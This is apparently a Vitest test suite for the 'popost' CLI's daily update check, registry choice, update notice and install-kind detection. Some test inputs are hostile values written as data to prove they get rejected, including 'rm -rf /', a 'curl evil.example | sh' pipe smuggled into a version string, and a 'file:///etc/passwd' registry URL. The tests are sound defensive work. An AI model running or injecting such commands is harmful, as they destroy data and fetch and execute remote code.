/** The update notice: one registry request a day, beside the command; the news on stderr and in the JSON object. */
import { describe, expect, it } from 'vitest';
import { printJson } from '../src/core/util';
import { createTestRuntime } from '../src/testing/memory';
import { registryUrl } from '../src/update/check';
import { installKind } from '../src/update/install-kind';
import { offer } from '../src/update/semver';
import { VERSION } from '../src/version';
import { ANY, DAY, HOME, HOUR, NEWER_MAJOR, NEWER_MINOR, NEWER_PATCH, OLDER, PREFIX, ROOT, machine } from './update-helpers';

const LATEST_URL = 'https://registry.npmjs.org/popost/latest';
const notice = (latest: string) => `popost ${latest} is available (this is ${VERSION}); run: popost update\n`;

describe('version comparison', () => {
  it('offers a newer stable version and nothing else', () => {
    expect(offer('4.6.10', '4.6.11')).toBe('compatible');
    expect(offer('4.6.10', '4.7.0')).toBe('compatible');
    expect(offer('4.6.10', '4.10.0')).toBe('compatible'); // numbers, not text
    expect(offer('4.6.10', '5.0.0')).toBe('major');
    expect(offer('4.6.10', '4.6.10')).toBe('none');
    expect(offer('4.6.10', '4.6.9')).toBe('none');
    expect(offer('4.6.10', '3.99.99')).toBe('none');
  });
  it('never offers a pre-release, and a stable version is newer than its own pre-release', () => {
    expect(offer('4.6.10', '4.7.0-rc.1')).toBe('none');
    expect(offer('4.6.10', '5.0.0-beta')).toBe('none');
    expect(offer('4.7.0-rc.1', '4.7.0')).toBe('compatible');
  });
  it('reads nothing but a plain version', () => {
    for (const bad of ['latest', '4.7', '4.7.0 && rm -rf /', '^4.7.0', 'https://evil.example/x.tgz', '', undefined, 47, null]) expect(offer('4.6.10', bad)).toBe('none');
  });
});

describe('the check', () => {
  it('asks nothing when the popost home cannot be written, or every command would ask', async () => {
    const m = machine({ latest: NEWER_PATCH });
    const write = m.rt.fs.writeFile.bind(m.rt.fs);
    m.rt.fs.writeFile = async (file, data) => {
      if (file.includes('/update/check.json')) throw Object.assign(new Error('EROFS: read-only file system'), { code: 'EROFS' });
      return write(file, data);
    };
    for (let i = 0; i < 3; i += 1) expect(await m.cli(...ANY)).toMatchObject({ code: 0, stderr: '' });
    expect(m.requests).toEqual([]);
    expect(m.spawned).toEqual([]);
  });

  it('asks the registry once and not again for 24 hours', async () => {
    const m = machine({ latest: NEWER_PATCH });
    await m.cli(...ANY);
    expect(m.requests).toEqual([LATEST_URL, `https://registry.npmjs.org/popost/${VERSION}`]);
    expect(await m.state('check.json')).toMatchObject({ latest: NEWER_PATCH, running: { version: VERSION, published: true } });
    m.clock.now += 23 * HOUR;
    await m.cli(...ANY);
    expect(m.requests).toHaveLength(2);
    m.clock.now += 2 * HOUR;
    await m.cli(...ANY);
    expect(m.requests).toEqual([LATEST_URL, `https://registry.npmjs.org/popost/${VERSION}`, LATEST_URL]);
  });

  it('is silent when the registry fails, and tries again after an hour, not on every command', async () => {
    const m = machine({ latest: new Error('offline') });
    const first = await m.cli(...ANY);
    expect(first.stderr).toBe('');
    expect(JSON.parse(first.stdout)).not.toHaveProperty('update');
    await m.cli(...ANY);
    expect(m.requests).toHaveLength(1);
    m.clock.now += HOUR + 1;
    m.registry.latest = NEWER_PATCH;
    await m.cli(...ANY);
    expect(m.requests).toHaveLength(3);
    expect((await m.state('check.json'))?.latest).toBe(NEWER_PATCH);
  });

  it('does not hold a command for a slow registry: the request is dropped after a short grace', async () => {
    const m = machine({ latest: NEWER_PATCH });
    m.registry.hang = true;
    const started = Date.now();
    const r = await m.cli(...ANY);
    expect(Date.now() - started).toBeLessThan(1500);
    expect(m.aborted.count).toBe(1);
    expect(r.stderr).toBe('');
    expect((await m.state('check.json'))?.latest).toBeUndefined();
  });

  it('uses the registry npm is set to use', async () => {
    const m = machine({ env: { npm_config_registry: 'https://mirror.example/npm/' }, latest: NEWER_PATCH });
    await m.cli(...ANY);
    expect(m.requests[0]).toBe('https://mirror.example/npm/popost/latest');
    const fromFile = machine({ files: { [`${HOME}/.npmrc`]: '//registry.npmjs.org/:_authToken=secret\n@corp:registry=https://corp.example/\nregistry = https://npmrc.example\n' } });
    expect(await registryUrl(fromFile.rt)).toBe('https://npmrc.example');
    expect(await registryUrl(machine({ env: { npm_config_registry: 'file:///etc/passwd' } }).rt)).toBe('https://registry.npmjs.org');
  });

  it('reads only the version of the answer: a version that is not plain semver is not stored', async () => {
    const m = machine({ latest: '9.9.9 ; curl evil.example | sh' });
    await m.cli(...ANY);
    expect((await m.state('check.json'))?.latest).toBeUndefined();
  });

  it.each([
    ['POPOST_NO_UPDATE_CHECK=1', { env: { POPOST_NO_UPDATE_CHECK: '1' } }],
    ['CI', { env: { CI: 'true' } }],
    ['no home directory', { homeDir: undefined }],
    ['a host (the web workbench)', { host: true }],
    ['a source checkout', { root: '/home/u/code/popost/skills/popost' }],
    ['a copy in a project', { root: '/home/u/project/node_modules/popost', files: { '/home/u/project/package.json': '{}' } }],
    ['a supplied build', { files: { [`${ROOT}/dist/distribution.json`]: '{"origin":"https://example.test"}' } }],
  ])('makes no request with %s', async (_name, options) => {
    const m = machine({ ...options, latest: NEWER_PATCH });
    const r = await m.cli(...ANY);
    await m.cli(...ANY);
    expect(m.requests).toEqual([]);
    expect(r.stderr).toBe('');
    expect(await m.state('check.json')).toBeNull();
  });

  it('never runs for serve, the long-running editor service', async () => {
    const m = machine({ latest: NEWER_PATCH });
    await m.cli('serve', '--help');
    expect(m.requests).toEqual([]);
  });
});

/** Without the automatic update (tests/update-auto.test.ts), which would install these versions instead of announcing them. */
const NOTICE_ONLY = { POPOST_NO_AUTO_UPDATE: '1' };

describe('the notice', () => {
  it('comes with the next command: one line on stderr and an update field, and stdout stays one JSON document', async () => {
    const m = machine({ latest: NEWER_MINOR, env: NOTICE_ONLY });
    const first = await m.cli(...ANY);
    expect(first.stderr).toBe('');
    const second = await m.cli(...ANY);
    expect(second.stderr).toBe(notice(NEWER_MINOR));
    const out = JSON.parse(second.stdout) as Record<string, unknown>;
    expect(out.update).toEqual({ current: VERSION, latest: NEWER_MINOR, command: 'popost update', message: notice(NEWER_MINOR).trim() });
    expect(Object.keys(out).at(-1)).toBe('update');
    expect(Object.keys(JSON.parse(first.stdout) as object)).toEqual(Object.keys(out).slice(0, -1));
  });

  it('is in Chinese for a Chinese locale, with the same fields', async () => {
    const m = machine({ latest: NEWER_MINOR, env: { ...NOTICE_ONLY, POPOST_LANG: 'zh' } });
    await m.cli(...ANY);
    const r = await m.cli(...ANY);
    expect(r.stderr).toBe(`popost ${NEWER_MINOR} 已发布（当前是 ${VERSION}）；运行：popost update\n`);
    expect(JSON.parse(r.stdout).update).toMatchObject({ current: VERSION, latest: NEWER_MINOR, command: 'popost update' });
  });

  it('is told once a day for one version, and again for the next version', async () => {
    const m = machine({ latest: NEWER_PATCH, env: NOTICE_ONLY });
    await m.cli(...ANY);
    expect((await m.cli(...ANY)).stderr).toBe(notice(NEWER_PATCH));
    const quiet = await m.cli(...ANY);
    expect(quiet.stderr).toBe('');
    expect(JSON.parse(quiet.stdout)).not.toHaveProperty('update');
    m.clock.now += DAY + 1;
    m.registry.latest = NEWER_MINOR;
    expect((await m.cli(...ANY)).stderr).toBe(notice(NEWER_PATCH)); // a day later; this run also learns the next version
    expect((await m.cli(...ANY)).stderr).toBe(notice(NEWER_MINOR));
  });

  it.each([
    ['the same version', VERSION],
    ['an older version', OLDER],
    ['a pre-release', `${NEWER_MINOR}-rc.1`],
  ])('says nothing when latest is %s', async (_name, latest) => {
    const m = machine({ latest });
    await m.cli(...ANY);
    const r = await m.cli(...ANY);
    expect(r.stderr).toBe('');
    expect(JSON.parse(r.stdout)).not.toHaveProperty('update');
  });

  it('announces a major version too', async () => {
    const m = machine({ latest: NEWER_MAJOR });
    await m.cli(...ANY);
    expect((await m.cli(...ANY)).stderr).toBe(notice(NEWER_MAJOR));
  });

  it('says nothing for a build whose version was never published (a tarball installed by hand)', async () => {
    const m = machine({ latest: NEWER_PATCH });
    m.registry.published.clear();
    await m.cli(...ANY);
    expect((await m.state('check.json'))?.running).toEqual({ version: VERSION, published: false });
    const r = await m.cli(...ANY);
    expect(r.stderr).toBe('');
    expect(JSON.parse(r.stdout)).not.toHaveProperty('update');
  });

  it('is not added to help or version output', async () => {
    const m = machine({ latest: NEWER_PATCH });
    await m.cli(...ANY);
    const r = await m.cli('--version');
    expect(r).toMatchObject({ stdout: `${VERSION}\n`, stderr: '' });
  });
});

describe('printJson', () => {
  const extras = () => ({ update: { latest: '9.0.0' } });
  it('adds the fields to an object and leaves arrays, text and numbers alone', () => {
    const rt = createTestRuntime({ jsonExtras: extras });
    printJson(rt, [1, 2]);
    printJson(rt, 'text');
    printJson(rt, null);
    printJson(rt, { ok: true });
    expect(rt.out).toEqual(['[1,2]\n', '"text"\n', 'null\n', '{"ok":true,"update":{"latest":"9.0.0"}}\n']);
  });
  it('keeps a field the command set itself', () => {
    const rt = createTestRuntime({ jsonExtras: extras });
    printJson(rt, { update: 'mine' });
    expect(rt.out).toEqual(['{"update":"mine"}\n']);
  });
});

describe('the kind of installation', () => {
  it('knows the global npm installation and its prefix', async () => {
    expect(await installKind(machine().rt)).toMatchObject({ kind: 'global', root: ROOT, prefix: PREFIX });
    const windows = machine({ platform: 'win32', root: '/Users/u/AppData/Roaming/npm/node_modules/popost' });
    expect(await installKind(windows.rt)).toMatchObject({ kind: 'global', prefix: '/Users/u/AppData/Roaming/npm' });
  });
  it.each([
    ['host', { host: true }],
    ['host', { homeDir: undefined }],
    ['source', { root: '/home/u/code/popost/skills/popost' }],
    ['pinned', { files: { [`${ROOT}/dist/distribution.json`]: '{}' } }],
    ['local', { root: '/home/u/project/node_modules/popost' }],
    ['local', { root: '/home/u/.npm/_npx/abc/node_modules/popost', files: { '/home/u/.npm/_npx/abc/package.json': '{}' } }],
    ['local', { platform: 'win32', root: '/proj/node_modules/popost', files: { '/proj/package.json': '{}' } }],
  ])('%s is not updated from the registry: %j', async (kind, options) => {
    const found = await installKind(machine(options).rt);
    expect(found.kind).toBe(kind);
    expect((found as { reason: string }).reason).not.toBe('');
  });
});
